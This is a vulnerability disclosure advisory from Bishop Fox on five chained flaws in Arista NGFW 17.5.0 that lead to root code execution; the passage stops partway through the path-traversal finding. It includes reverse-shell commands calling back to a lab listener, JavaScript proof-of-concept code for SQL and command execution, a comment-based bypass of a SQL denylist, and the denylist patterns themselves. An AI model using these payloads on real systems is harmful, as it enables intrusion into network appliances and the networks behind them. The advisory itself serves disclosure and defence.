---
title: bishopfox-logo-grey
source: https://bishopfox.com/blog/arista-next-generation-firewall-17-5-0
source_host: bishopfox.com
clip_date: 2026-12-09T08:48:29+08:00
trace_id: ce32b815-2fd4-41fa-9982-6c6a4f7082b5
content_hash: aceed04bdb12b20b14633a2d371f05f8ff0292322f327a7379a6dadc211621a4
status: synced
tags:
  - 漏洞分析
  - 网络工具
series: null
feed_source: Bishop Fox
ai_summary: Bishop Fox 在 Arista NGFW 17.5.0 中发现五个漏洞，其中多个可组合成从低权限 Reports 用户到 root 的远程代码执行链，已在 17.5.1 修复。
ai_summary_style: key-points
images_status:
  total: 2
  succeeded: 2
  failed_urls: []
notion_page_id: 43175244-d011-8165-a428-f728e3e66a87
ioc:
  cves:
    - CVE-2019-9193
    - CVE-2026-136812
    - CVE-2026-136813
    - CVE-2026-136814
    - CVE-2026-136815
    - CVE-2026-136816
    - CVE-2026-25621
  cwes:
    - CWE-20
    - CWE-23
    - CWE-78
    - CWE-918
  hashes: []
  domains: []
  tools: []
  techniques: []
---

> 💡 **AI 总结（key-points）**
>
> Bishop Fox 在 Arista NGFW 17.5.0 中发现五个漏洞，其中多个可组合成从低权限 Reports 用户到 root 的远程代码执行链，已在 17.5.1 修复。
> 
> - **整体危害：** 五个漏洞（含一个对 CVE-2026-25621 修复的绕过）可串联，从仅能登录 Reports 界面的普通账户获得 root 任意命令执行；官方修复版本为 17.5.1（2026-11-11 发布）。
> - **RPC 过度开放（CVE-2026-136812）：** `/reports/JSON-RPC` 的 `getEventsResultSet` 等方法返回 `ResultSetReader`，其 `getConnection()` 泄露 JDBC 连接，可执行任意 SQL，用 `pg_read_file` 读文件、大对象 `lo_export` 写文件、`COPY TO PROGRAM` 以 postgres 身份执行命令。
> - **DaemonManager 代码执行（CVE-2026-136813）及 SSRF（CVE-2026-136816）：** 管理员可通过 `incrementUsageCount` + `setExtraRestartCommand` + `enableRequestMonitoring` 注入任意重启命令并由 5 秒轮询的 `handleRequestCheck` 执行；同一接口的 host/port/transmitString 可控，等于盲 TCP 客户端，可内网扫描与协议攻击且不留日志。
> - **SQL 扫描器绕过（CVE-2026-136814）：** `reports-sql-scanner.py` 先剥离注释再匹配但执行的是原始文件，`COPY (SELECT '') TO/**/PROGRAM '...'` 在扫描时变成 `TOPROGRAM` 而逃过正则，管理员上传备份即可获得 postgres shell。
> - **路径穿越（CVE-2026-136815）：** Captive Portal 的 `custom_handler` 未过滤 `APPID`，`APPID=25/../../../../../../dev/shm` 从 www-data 上下文加载自定义 `custom.py`，借 uvmlogin 组绕过 JSON-RPC 认证实现 root 执行；建议直接删除该死代码并对 `APPID` 做整数白名单、规范化路径校验。

The following document describes vulnerabilities identified by Bishop Fox staff in Arista Next Generation Firewall (NGFW) version 17.5.0. The vulnerabilities were discovered during independent research.

**Product Vendor**

Arista Networks

**Product Description**

Arista NGFW is a modular, browser-based next-generation firewall and unified threat management (UTM) platform for network security, filtering, and traffic control. The product’s official website is [https://edge.arista.com/ng-firewall/](https://edge.arista.com/ng-firewall/). The latest version of Arista NGFW is 17.5.1, released on Nov. 11, 2026.

**Affected Version**

17.5.0

**Summary of Findings**

Bishop Fox staff identified five vulnerabilities in Arista NGFW 17.5.0. The most severe issues allowed Bishop Fox staff to execute arbitrary commands as the root user on the appliance.

Bishop Fox staff found that by chaining several of the vulnerabilities together, they could execute arbitrary code on the Arista NG Firewall appliance from an unprivileged account with authenticated access to the Reports web interface. One of the identified vulnerabilities is a bypass for the fix of CVE-2026-25621, an insecure input validation vulnerability that Bishop Fox reported on December 11, 2025.

**Recommended Solution or Mitigation**

Update to Arista NGFW version 17.5.1 or later

Restrict access to the web user interface to trusted networks only

**Timeline**

-   07/29/2026: Initial discovery
-   10/06/2026: Contact with vendor
-   10/06/2026: Vendor acknowledged report reception
-   10/14/2026: Vendor validated reported vulnerabilities
-   11/11/2026: Vendor released patched version 17.5.1
-   12/08/2026: Vulnerabilities publicly disclosed

**Credits**

-   [Ronan Kervella](https://bishopfox.com/authors/ronan-kervella), Senior Security Engineer, Bishop Fox

## Arista NGFW 17.5.0 Vulnerabilities

## Overly Permissive RPC Mechanism Medium

### Definition

An overly permissive remote procedure call (RPC) mechanism occurs when an RPC interface exposes more features to its consumers than necessary, resulting in the exposure of sensitive information or dangerous functions to end users.

### Public Identifier

CVE-2026-136812

### Details

Bishop Fox staff determined that a nonprivileged user with online access to the Reports application could execute arbitrary SQL statements on the underlying PostgreSQL database used by the appliance. Bishop Fox staff exploited this issue to read and write arbitrary files on the appliance, as well as execute arbitrary commands on the underlying system as the postgres user. An attacker who successfully exploited the vulnerability would obtain control over the appliance at an operating system (OS) level, and gain a foothold in the environment where the device was deployed.

Exploitation can be performed against a vulnerable device using the `reports_rce.py` script from the exploit code package included with this report. In addition to the command to be executed on the appliance, the script accepts the target host, a Reports user account name, and the user account’s password as positional arguments:

```scala
$ uv run reports_rce.py \ 
    --command 'nc -e /bin/bash 10.20.0.42 1234' \ 
    10.10.0.235 \ 
    bob@localhost \ 
    superbob 
[*] Logging in as 'bob@localhost' (realm=Reports) ... 
[+] Session established. 
[*] Writing custom handler to /dev/shm/custom.py ... 
[+] Large object created with OID 98687. 
custom handler: 100%|███████████████████| 342/342 [00:01<00:00, 314B/s] 
[+] Large object 98687 exported to /dev/shm/custom.py. 
[*] Attempting to trigger handler: GET https://10.10.0.235/capture/handler.py/custom_handler?APPID=0/../../../../../../dev/shm 
[!] Response: 500 
…omitted for brevity… 
[*] Attempting to trigger handler: GET https://10.10.0.235/capture/handler.py/custom_handler?APPID=25/../../../../../../dev/shm 
[+] Exploit completed
```

**Figure** **1** – Exploit tool chaining the overly permissive RPC mechanism together with path traversal to achieve command execution as the `root` user account

When tested in a lab environment, the script triggered a reverse shell connection as the `root` user account to a netcat listener established by Bishop Fox staff:

```
$ ncat -klvp 1234 
Ncat: Version 7.991 ( https://nmap.org/ncat ) 
Ncat: Listening on [::]:1234 
Ncat: Listening on 0.0.0.0:1234 
Ncat: Connection from 10.10.0.235:5546. 
id 
uid=0(root) gid=0(root) groups=0(root) 
uname -a 
Linux arista.home.lan 5.10.0-27-untangle-amd64 #1 SMP Debian 5.10.205-2+untangle3bullseye (2024-05-21) x86_64 GNU/Linux
```

**Figure** **2** – Reverse shell in the context of the root user account obtained via the exploit chain

Bishop Fox staff discovered the vulnerability while reviewing the source code of the RPC interfaces exposed through the Reports JSON-RPC mechanism. The `ReportsManager` interface exposed by the `ReportsContextImpl` class had three methods that returned a `ResultSetReader` object:

```scala
public class ReportsContextImpl implements UtJsonRpcServlet.ReportsContext 
{     
    public class ReportsManagerImpl extends com.untangle.app.reports.ReportsManagerImpl 
    { 
…omitted for brevity… 
    public ResultSetReader getEventsResultSet( final ReportEntry entry, final SqlCondition[] extraConditions, final int limit ) 
        { 
            return super.getEventsResultSet(resolveEntry(entry), extraConditions, limit); 
        } 
…omitted for brevity… 
    } 
}
```

**Figure** **3** **\-** Publicly accessible RPC method returning a ResultSetReader object

The ResultSetReader object exposed a `java.sql.Connection` object through its `getConnection` getter:

```java
import java.sql.Connection; 
…omitted for brevity…  

public class ResultSetReader implements Runnable 
{ 
    private ResultSet resultSet; 
    private Connection connection; 
    private Statement statement; 
    private final Thread thread; 
…omitted for brevity… 
    public Connection getConnection() 
    { 
        return this.connection; 
    } 
…omitted for brevity… 
}
```

**Figure** **4** - ResultSetReader exposing its JDBC connection object through a getter

This meant that an RPC call to a method like `getEventsResultSet` would allow a user to access the JDBC connection through the `ResultSetReader.getConnection` method. This connection object could then be used to execute arbitrary SQL statements via the JSON-RPC interface. Bishop Fox staff demonstrated this issue by running the following PoC exploit in their web browser's JavaScript console while logged in to the Reports application as a low-privilege user:

```javascript
// Obtain the restricted Reports manager. 
var manager = rpc.ReportsContext.reportsManager();  

// Use any configured EVENT_LIST report to obtain a live ResultSetReader. 
var entry = manager.getReportEntries().list.find(function (e) { 
    return e.type === 'EVENT_LIST' && e.uniqueId; 
}); 
var reader = manager.getEventsResultSet(entry, [], 1); 
 
// Escape from ResultSetReader to the underlying JDBC connection. 
var connection = reader.getConnection(); 
var statement = connection.createStatement(); 
 
// Execute arbitrary SQL through the PostgreSQL JDBC connection. 
statement.execute("SELECT pg_read_file('/etc/passwd')"); 
 
var resultSet = statement.getResultSet(); 
resultSet.next(); 
console.log(resultSet.getString(1)); 
 
resultSet.close(); 
statement.close(); 
reader.closeConnection(); 
 
root:x:0:0:root:/root:/bin/zsh 
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin 
bin:x:2:2:bin:/bin:/usr/sbin/nologin 
sys:x:3:3:sys:/dev:/usr/sbin/nologin 
sync:x:4:65534:sync:/bin:/bin/sync 
games:x:5:60:games:/usr/games:/usr/sbin/nologin 
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin 
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin 
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin 
…omitted for brevity…
```

**Figure** ****5**** **\-** JavaScript exploit that reads the /etc/passwd file from the remote server

On top of reading arbitrary files using `pg_read_file`, Bishop Fox staff confirmed they could write arbitrary files to the server's file system using PostgreSQL large object methods (`lo_create, lo_put, lo_export`), as well as execute arbitrary commands as the `postgres` system user using the `COPY (SELECT '') TO PROGRAM …` instructions.

Moreover, the ability to write arbitrary content to the file system, chained together with the Path Traversal and Arbitrary Code Execution findings, allowed Bishop Fox staff to achieve remote code execution as the `root` user account.

### Affected Locations

**Endpoint**

-   /reports/JSON-RPC
-   HTTP method: POST

**Source Code**

-   reports/servlets/reports/src/com/untangle/uvm/reports/jabsorb/ReportsContextImpl.java
-   getEventsResultSet
-   getEventsForDateRangeResultSet
-   getEventsForTimeframeResultSet

**Total Instances** **3**

### Recommendations

To remediate this overly permissive RPC mechanism vulnerability, Bishop Fox staff recommend the following actions:

-   Avoid returning a `ResultSetReader` object for the affected methods. Instead, return a list of `JSONObject` that contain the properties expected to be accessed and displayed by the frontend.

### Additional Resources

WASP – Least Privilege Principle

[https://owasp.org/www-community/controls/Least_Privilege_Principle](https://owasp.org/www-community/controls/Least_Privilege_Principle)

## Arbitrary Code Execution – DaemonManager Medium

### Definition

Arbitrary code execution occurs when attackers execute code on a target machine within the same context as a compromised process. As a result, the machine cannot differentiate between trusted and untrusted code and will execute commands under the privileges of the original process.

### Public Identifier

CVE-2026-136813

### Details

Bishop Fox staff determined that Arista NG Firewall version 17.5 was vulnerable to arbitrary code execution through the `DaemonManager` interface exposed via the administration interface’s JSON-RPC mechanism, and exploited the vulnerability to execute commands as the `root` user account on the appliance. An attacker with administrative credentials for the web interface could exploit this vulnerability to obtain control of an affected appliance and any network traffic it processes.

Bishop Fox staff demonstrated exploitation of this vulnerability by logging into the Arista NG Firewall web interface, then executing the JavaScript code below in their web browser’s JavaScript console. In this case, the IP address of the appliance was `10.10.0.226`, and the IP address of the attacking system was `10.20.0.42`.

```javascript
rpc.UvmContext.daemonManager().incrementUsageCount('man-db'); 
rpc.UvmContext.daemonManager().setExtraRestartCommand( 
    'man-db', 'nc -e /bin/bash 10.20.0.42 1234', 2 
); 
rpc.UvmContext.daemonManager().enableRequestMonitoring( 
    'man-db', 2, '10.20.0.42', 1233, 'test', 'hello' 
);
```

**Figure** **6** **–** Exploit chain registering a daemon, storing a payload, and triggering execution

The appliance connected back to a listener established by Bishop Fox staff with a shell running as the `root` user account, as shown below:

```
$ ncat -klvp 1234 
Ncat: Listening on 0.0.0.0:1234 
Ncat: Connection from 10.10.0.226:4846. 
id 
uid=0(root) gid=0(root) groups=0(root) 
uname -a 
Linux arista-ngfw-17-5-0.home.lan 5.10.0-27-untangle-amd64 #1 SMP Debian 
5.10.205-2+untangle3bullseye (2024-05-21) x86_64 GNU/Linux
```

**Figure** **7** **–** Reverse shell running as the root user account on the appliance

The exploit code targeted the Arista NG Firewall administration interface’s JSON-RPC mechanism, which exposed server-side Java objects to the browser. The `DaemonManager` interface, which provides functionality to start, stop, reload, and monitor Linux systemd units, was registered as a callable object through the `SafeUvmContextImpl` class. Any authenticated administrator could invoke its methods directly from the browser’s JavaScript console using the built-in `rpc` object. The exploit chain described below uses three of these methods in sequence.

First, an attacker would need to register a daemon object by calling `incrementUsageCount` with an arbitrary daemon name. This method calls `getDaemonObject`, which would create a new `DaemonObject` in the internal `daemonHashMap` if one did not already exist:

```java
public void incrementUsageCount(String daemonName) 
{ 
    DaemonObject daemonObject = getDaemonObject(daemonName); 
    synchronized (daemonObject) { 
        int newUsageCount = daemonObject.usageCount + 1; 
        daemonObject.usageCount = newUsageCount; 
 
        if (newUsageCount == 1) { 
            execDaemonControlEvil(daemonName, "start"); 
        } 
    } 
} 
…omitted for brevity… 
private synchronized DaemonObject getDaemonObject(String daemonName) 
{ 
    DaemonObject daemonObject = daemonHashMap.get(daemonName); 
 
    if (daemonObject == null) { 
        daemonObject = new DaemonObject(daemonName); 
        daemonHashMap.put(daemonName, daemonObject); 
    } 
 
    return daemonObject; 
}
```

**Figure** **8** **\-** incrementUsageCount andgetDaemonObject methods

Then, they would need to store a malicious command in the newly created `DaemonObject`. An attacker could achieve this by calling the `setExtraRestartCommand` method exposed via the `DaemonManager` interface:

```typescript
public void setExtraRestartCommand(String daemonName, 
       String extraRestartCommand, long extraRestartDelay) 
{ 
    DaemonObject daemonObject = getDaemonObject(daemonName); 
    synchronized (daemonObject) { 
        daemonObject.extraRestartCommand = extraRestartCommand; 
        daemonObject.extraRestartDelay = extraRestartDelay; 
    } 
}
```

**Figure** **9** **\-** `setExtraRestartCommand` setter exposed via the `DaemonManager` interface

This attacker-controlled restart command would be executed by the `handleRequestCheck` method than ran every five seconds for monitored daemons:

```typescript
private void handleRequestCheck(DaemonObject object) 
    {
        synchronized (object) { 
            …omitted for brevity… 
            boolean restart = false; 
            …omitted for brevity… 
            try { 
                InetSocketAddress address = new InetSocketAddress(object.hostString, object.hostPort); 
                socket = new Socket(); 
                socket.connect(address, 1000); 
                socket.setSoTimeout(1000); 
                txstream = new DataOutputStream(socket.getOutputStream()); 
                rxstream = new DataInputStream(socket.getInputStream()); 
                txstream.writeBytes(object.transmitString); 
                txcount = txstream.size(); 
                rxcount = rxstream.read(buffer); 
            }catch (Exception exn) { 
                …omitted for brevity… 
                restart = true; 
            } finally { 
                …omitted for brevity… 
            } 
            …omitted for brevity… 
            if (restart == false) { 
                String haystack = new String(buffer, 0, rxcount); 
                if (haystack.contains(object.searchString) == false) restart = true; 
            } 
            // if restart is we can just return 
            if (restart == false) return; 
            …omitted for brevity… 
            if (object.extraRestartCommand != null) { 
                try { 
                    object.wait(object.extraRestartDelay); 
                } catch (Exception exn) { 
                } 
                execDaemonControlSafe(null, object.extraRestartCommand); 
            } 
        } 
}
```

**Figure** **10** **–** daemon restart workflow in the `handleRequestCheck` method

As shown above, the `handleRequestCheck` method would try to connect to a host and port stored in the DaemonObject object, send a control sequence as a string, then read the returned message on the TCP socket. If the returned value did not include a specific string, or if the connection failed, the restart variable would be set to `true` and the method would call `execDaemonControlSafe` with the attacker supplied `extraRestartCommand`. The `execDaemonControlSafe` was a wrapper around the `execManager.execOutput` method:

```typescript
private void execDaemonControlSafe(String daemonName, String command){ 
        execDaemonControlSafe(daemonName, command, true); 
    } 
    …omitted for brevity… 
private String execDaemonControlSafe(String daemonName, String command, boolean log) 
    { 
        String output; 
        String cmdLabel; 
        if (daemonName == null) { 
            // raw extraRestartCommand path - preserved by API contract 
            cmdLabel = command; 
            output = UvmContextFactory.context().execManager().execOutput(command); 
        } else { 
                …omitted for brevity… 
        } 
        return output; 
    }
```

**Figure** **11** **–** Cascade of calls to execManager.execOutput from execDaemonControlSafe

Finally, to piece it all together, an attacker would need to enable `REQUEST` type monitoring on their `DaemonObject` object through the `enableRequestMonitoring` method, pointing the health check at a host and port combination that was guaranteed to fail:

```typescript
public boolean enableRequestMonitoring( 
        String daemonName, long secondInterval, String hostString, 
        int hostPort, String transmitString, String searchString) 
{ 
    DaemonObject daemonObject = daemonHashMap.get(daemonName); 
    if (daemonObject == null) return (false); 
 
    daemonObject.monitorType = MonitorType.REQUEST; 
    daemonObject.monitorInterval = (secondInterval * 1000); 
    daemonObject.hostString = hostString; 
    daemonObject.hostPort = hostPort; 
    daemonObject.transmitString = transmitString; 
    daemonObject.searchString = searchString; 
    daemonObject.lastCheck = System.currentTimeMillis(); 
    return (true); 
}
```

**Figure** **12** **–** enableRequestMonitoring method

Bishop Fox staff noted that the alternative `DAEMON` monitoring type, handled by the `handleDaemonCheck` method, contained a logic error that prevented its restart path from ever being reached: the `count` variable computed through `String.split()` always returned at least 1, so the early return condition was always satisfied. As a result, `REQUEST` type monitoring was the only viable path to trigger code execution.

### Affected Locations

**Source Code**

uvm/impl/com/untangle/uvm/DaemonManagerImpl.java

**Total Instances** **1**

### Recommendations

To remediate this instance of arbitrary code execution, Bishop Fox staff recommend the following actions:

-   Remove the ability to set arbitrary commands through `setExtraRestartCommand`. If extra restart commands are required, implement a strict allowlist of pre-approved commands.
-   Consider removing the DaemonManager interface from the SafeUvmContext class to prevent exposure of its APIs to the web interface, since no current frontend code directly calls any of the methods from this interface.
-   Validate all inputs to `enableRequestMonitoring` to prevent attacker-controlled host and port values from being used in health checks. Restrict monitoring targets to localhost or to known internal services.
-   Use `execCommand()` with explicit argument lists instead of `execOutput()` with shell-interpreted strings, to prevent command injection.

### Additional Resources

OWASP – Command Injection

[https://owasp.org/www-community/attacks/Command_Injection](https://owasp.org/www-community/attacks/Command_Injection)

OWASP Cheat Sheet Series – OS Command Injection Defense

[https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html](https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html)

CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')

[https://cwe.mitre.org/data/definitions/78.html](https://cwe.mitre.org/data/definitions/78.html)

## Insecure Input Validation – Reports Database Restore Medium

### Definition

Insecure input validation occurs when an application does not perform strong input validation, check all input, apply the correct validation routine based on the input type, or apply the validation routines on the server side.

### Public Identifier

CVE-2026-136814

### Details

Bishop Fox staff determined that Arista NG Firewall version 17.5 was vulnerable to insecure input validation and exploited the vulnerability to execute arbitrary commands on the appliance as the `postgres` user account. An attacker with access to administrator credentials for the web interface could exploit this issue to obtain access to the appliance’s underlying operating system, as well as any content stored in the appliance’s PostgreSQL database. This vulnerability is a bypass for the fix that Arista introduced for CVE-2026-25621, an arbitrary SQL execution vulnerability in the Reports application’s database backup restore feature that Bishop Fox reported on December 11, 2025.

The original vulnerability allowed an administrator to upload a GZIP-compressed SQL file through the Restore backup feature, with the SQL statements in the file being executed directly against the local PostgreSQL database. The original finding demonstrated that an administrator could craft a malicious SQL backup file containing a `COPY ... TO PROGRAM` statement to achieve arbitrary command execution as the `postgres` user account.

To address the issue, the vendor introduced the `reports-sql-scanner.py` script, which scanned uploaded SQL backup archives for dangerous patterns before restoring them:

```python
DANGEROUS_PATTERNS = [ 
    re.compile(r"\bcopy\b[\s\S]*?\b(to|from)\b[\s\S]*?\bprogram\b", 
               re.IGNORECASE), 
    re.compile(r"\\!", re.IGNORECASE), 
    re.compile(r"\\copy\b", re.IGNORECASE), 
    re.compile(r"\blanguage\s+c\b", re.IGNORECASE), 
…omitted for brevity… 
    re.compile(r"^\s*insert\b", re.IGNORECASE), 
]
```

**Figure** **13** **–** Regular expression denylist used by reports-sql-scanner.py

The script processed the SQL file by first stripping comments, then checking each resulting statement against the denylist:

```python
def strip_sql_comments_line(line: str) -> str: 
    """Remove block and line comments without touching SQL structure.""" 
    line = re.sub(r"/\*.*?\*/", EMPTY_STRING, line) 
    line = re.sub(r"--.*$", EMPTY_STRING, line) 
    return line
```

**Figure** **14** **–** Comment stripping performed before denylist check

Bishop Fox staff identified two flaws in this approach.

First, the script stripped SQL comments before running the dangerous pattern check but never wrote the stripped content back to disk — the original, unmodified SQL file was the one PostgreSQL ultimately executed. An attacker could therefore use SQL block comments to break up dangerous keywords so that the regular expressions no longer matched after stripping, while PostgreSQL still interpreted the original content as intended. For example, Bishop Fox staff used the following payload:

```
COPY (SELECT '') TO/**/PROGRAM 'nc -e /bin/bash 10.20.0.42 1234';
```

**Figure** **15** **–** Payload using a block comment to split the `TO PROGRAM` keywords

After comment stripping, the scanner evaluated the following statement instead:

```
COPY (SELECT '') TOPROGRAM 'nc -e /bin/bash 10.20.0.42 1234';
```

**Figure** **16** **–** Payload as seen by the scanner once comments had been stripped

The `COPY ... TO ... PROGRAM` pattern no longer matched, because `TO` and `PROGRAM` had been merged into the single token `TOPROGRAM`. PostgreSQL, however, received the original SQL with the block comment intact and correctly parsed `TO/**/PROGRAM` as `TO PROGRAM`.

Second, the denylist was designed primarily to catch the specific `COPY ... TO PROGRAM` payload described in the original report. Other dangerous PostgreSQL capabilities, such as using `COPY (SELECT ...) TO '/path'` for arbitrary file write, were not covered.

To demonstrate the bypass, Bishop Fox staff crafted a malicious SQL backup file:

```powershell
$ PAYLOAD="COPY (SELECT '') TO/**/PROGRAM 'bash -c \"bash -i \ 
    >&/dev/tcp/10.20.0.42/1234 0>&1\"';" 
$ echo "$PAYLOAD" | gzip > malicious.sql.gz
```

**Figure** **17** **–** Crafting a malicious SQL backup archive that bypasses the scanner

After the archive was uploaded through the web interface, the scanner accepted the file, and PostgreSQL executed the embedded payload:

```
$ ncat -klvp 1234 
Ncat: Listening on 0.0.0.0:1234 
Ncat: Connection from 10.10.0.226:4364. 
postgres@arista-ngfw-17-5-0:~$ id 
uid=115(postgres) gid=120(postgres) groups=120(postgres),116(ssl-cert)
```

**Figure** **18** **–** Command execution as the `postgres` user following the scanner bypass

Because the scanner validated content that differed from the content that was actually executed, any keyword-based pattern in the denylist could be defeated in the same manner.

### Affected Locations

**Endpoint**

-   /admin/upload with type reportsDataRestore

-   HTTP method: POST

**Source Code**

reports/hier/usr/share/untangle/bin/reports-sql-scanner.py

**Total Instances** **1**

### Recommendations

To remediate this insecure input validation vulnerability, Bishop Fox staff recommend the following actions:

-   Abandon regular expression–based denylisting as the primary defense. Denylists are inherently incomplete and are prone to bypasses through encoding, comment injection, and keyword obfuscation.
-   Restrict the PostgreSQL account used for backup restoration to only the minimum required privileges. Specifically, revoke `COPY ... TO PROGRAM` capabilities and large object function access from the application’s database role.
-   If the scanner is retained as a defense-in-depth measure, validate the stripped version of the SQL against the patterns **and** use that same stripped version for execution — or, preferably, parse the SQL with a proper SQL parser instead of regular expressions.
-   Consider using `pg_restore` with a restricted role instead of executing raw SQL statements from user-supplied files.

### Additional Resources

OWASP Cheat Sheet Series – Input Validation

[https://cheatsheetseries.owasp.org/cheatsheets/Input_Validation_Cheat_Sheet.html](https://cheatsheetseries.owasp.org/cheatsheets/Input_Validation_Cheat_Sheet.html)

PostgreSQL – CVE-2019-9193: Not a Security Vulnerability

[https://www.postgresql.org/about/news/cve-2019-9193-not-a-security-vulnerability-1935/](https://www.postgresql.org/about/news/cve-2019-9193-not-a-security-vulnerability-1935/)

CWE-20: Improper Input Validation

[https://cwe.mitre.org/data/definitions/20.html](https://cwe.mitre.org/data/definitions/20.html)

## Server-Side Request Forgery – DaemonManager Medium

### Definition

Server-side request forgery (SSRF) occurs when a server sends a malicious request on behalf of a user. This vulnerability turns a server-side component into a proxy, allowing requests to be routed through the application to a destination of the attacker’s choosing.

### Public Identifier

CVE-2026-136816

### Details

Bishop Fox staff determined that Arista NG Firewall version 17.5 was vulnerable to server-side request forgery through the `DaemonManager` interface. An attacker with administrative credentials for the web interface could exploit this vulnerability to send arbitrary data to TCP services accessible from the appliance. For example, if an Arista NG Firewall was used to segment a Payment Card Industry (PCI) network from the rest of an organization’s environment, an attacker could potentially send messages to services inside the PCI network. While an attacker with the necessary credentials could achieve similar results by modifying the firewall policy to allow the traffic, exploiting this vulnerability would allow the attacker to prevent the traffic from being logged by the appliance.

As described in the Arbitrary Code Execution – DaemonManager finding, the `DaemonManager` interface was exposed to authenticated administrators through JSON-RPC and its methods could be called directly from the browser’s JavaScript console. The `enableRequestMonitoring` method allowed an authenticated administrator to configure arbitrary host, port, and content parameters for daemon health checks, effectively turning the appliance into a blind TCP client.

When `REQUEST` type monitoring was enabled for a daemon, the following `handleRequestCheck` method would be called every 5 seconds:

```typescript
private void handleRequestCheck(DaemonObject object) 
{ 
    synchronized (object) { 
…omitted for brevity… 
        try { 
            InetSocketAddress address = new InetSocketAddress( 
                object.hostString, object.hostPort); 
            socket = new Socket(); 
            socket.connect(address, 1000); 
            socket.setSoTimeout(1000); 
            txstream = new DataOutputStream(socket.getOutputStream()); 
            rxstream = new DataInputStream(socket.getInputStream()); 
            txstream.writeBytes(object.transmitString); 
            txcount = txstream.size(); 
            rxcount = rxstream.read(buffer); 
        } catch (Exception exn) { 
…omitted for brevity… 
            restart = true; 
        } 
…omitted for brevity… 
    } 
}
```

**Figure** **19** **–** handleRequestCheck method

As highlighted above, this method would connect via TCP to a specified host and port, then send a message on the opened socket. Bishop Fox staff found that an attacker with administrator access to the web interface could control the `hostString`, `hostPort`, and `transmitString` of the `DaemonObject` object by calling the RPC exposed `enableRequestMonitoring` method:

```typescript
public boolean enableRequestMonitoring( 
        @SafeCheckParam(SafeType.ALPHANUM) String daemonName, 
        long secondInterval, 
        String hostString, 
        int hostPort, 
        String transmitString, 
        @SafeCheckParam(SafeType.ALPHANUM) String searchString) 
    { 
        DaemonObject daemonObject = daemonHashMap.get(daemonName); 
        if (daemonObject == null) return (false); 
 
        daemonObject.monitorType = MonitorType.REQUEST; 
        daemonObject.monitorInterval = (secondInterval * 1000); 
        daemonObject.hostString = hostString; 
        daemonObject.hostPort = hostPort; 
        daemonObject.transmitString = transmitString; 
        daemonObject.searchString = searchString; 
        daemonObject.lastCheck = System.currentTimeMillis(); 
        return (true); 
}
```

**Figure** **20** **–** enableRequestMonitoring method

Together, these parameters provided a TCP client with the following characteristics:

-   **Arbitrary target:** any combination of host and TCP port reachable from the appliance could be targeted, including internal network services, services bound to localhost, and cloud metadata endpoints.
-   **Arbitrary payload:** the `transmitString` parameter allowed arbitrary UTF-16 strings to be sent over the TCP connection, enabling protocol-specific attacks against services such as HTTP servers, Redis, and ClamAV.
-   **Minimal feedback:** the response data was read into a buffer and checked against `searchString` but the full response data was not retained.
-   **Persistent:** the monitoring thread repeated the request at the configured interval, which could be used to maintain access to internal services but also resulted in repeated requests to the target.

Bishop Fox staff ran the following JavaScript code in their web browser while connected as an administrator to the NGFW web interface to demonstrate the issue:

```
rpc.UvmContext.daemonManager().incrementUsageCount('ssrf-test'); 
rpc.UvmContext.daemonManager().enableRequestMonitoring( 
    'ssrf-test', 5, '10.20.0.42', 1234, 'GET /test HTTP/1.1\r\nHost: 10.20.0.42\r\n\r\n', 'expected' 
);
```

**Figure** **21** **–** Configuring the appliance to connect to a local HTTP server

This caused the appliance to connect to the local HTTP service at 10.20.0.42 on port 1234 every five seconds and send the HTTP request defined as the `transmitString`. As a result, the HTTP listener on 10.20.42 successfully received the requests:

```
$ python3 -m http.server 1234 
Serving HTTP on :: port 1233 (http://[::]:1234/) ... 
::ffff:10.10.0.226 - - [29/Jul/2026 09:35:30] "GET /test HTTP/1.1" 200 -
```

**Figure** **22** - HTTP listener on Bishop Fox's staff server

Although the response was not returned to the attacker, the connection itself could be used for port scanning, service enumeration, and protocol-level attacks against internal services that were otherwise unreachable from the attacker’s network position.

### Affected Locations

**Source Code**

uvm/impl/com/untangle/uvm/DaemonManagerImpl.java:280-299 — enableRequestMonitoring()

**Total Instances** **1**

### Recommendations

To remediate this server-side request forgery vulnerability, Bishop Fox staff recommend the following actions:

-   Consider removing the `DaemonManager` interface from the `SafeUvmContext` class to prevent exposure of its APIs to the web interface, since no current frontend code directly calls any of the methods from this interface.

### Additional Resources

Bishop Fox – Vulnerable by Design: Understanding Server-Side Request Forgery

[https://bishopfox.com/blog/understanding-server-side-request-forgery](https://bishopfox.com/blog/understanding-server-side-request-forgery)

OWASP Cheat Sheet Series – Server-Side Request Forgery Prevention

[https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)

CWE-918: Server-Side Request Forgery (SSRF)

[https://cwe.mitre.org/data/definitions/918.html](https://cwe.mitre.org/data/definitions/918.html)

## Path Traversal Low

### Definition

Path traversal occurs when an application uses unsanitized user input to build file paths. Attackers can manipulate these inputs — often by injecting sequences such as `../` — to access files outside the intended directory. This can expose sensitive files on the server, such as configuration files, credentials, or source code.

### Public Identifier

CVE-2026-136815

### Details

Bishop Fox staff determined that Arista NG Firewall version 17.5 was vulnerable to path traversal in the Captive Portal `custom_handler` function and exploited the vulnerability — in combination with the SQL injection issue described in finding 1 — to execute arbitrary code as the root user account on the appliance. An attacker could exploit the same combination of findings to obtain persistent, unrestricted access to the appliance at an operating system level.

The `custom_handler` function was exposed to HTTP clients through the Apache `mod_python` module as part of the Captive Portal application of the Arista NG Firewall. It dynamically loaded and executed Python code from a path derived from an unsanitized, user-supplied parameter named `APPID`. The relevant code from the `custom_handler` function is shown below:

```python
def custom_handler(req): 
    # first we need to extract the args so we can find the appid 
    args = _split_args(req.args); 
    # make sure we have a valid appid 
    if (not 'APPID' in args): 
        raise Exception("The appid argument was not passed to custom_hander") 
 
    # construct the absolute and relative paths to the custom files 
    rawpath = req.filename[:req.filename.rindex('/')] + "/custom_" + \ 
              str(args['APPID']) + "/" 
    webpath = "/capture/custom_" + str(args['APPID']) + "/" 
 
    # import the custom.py 
    cust = _import_file(rawpath + "custom") 
    if not cust: 
        raise Exception("Unable to locate or import custom.py") 
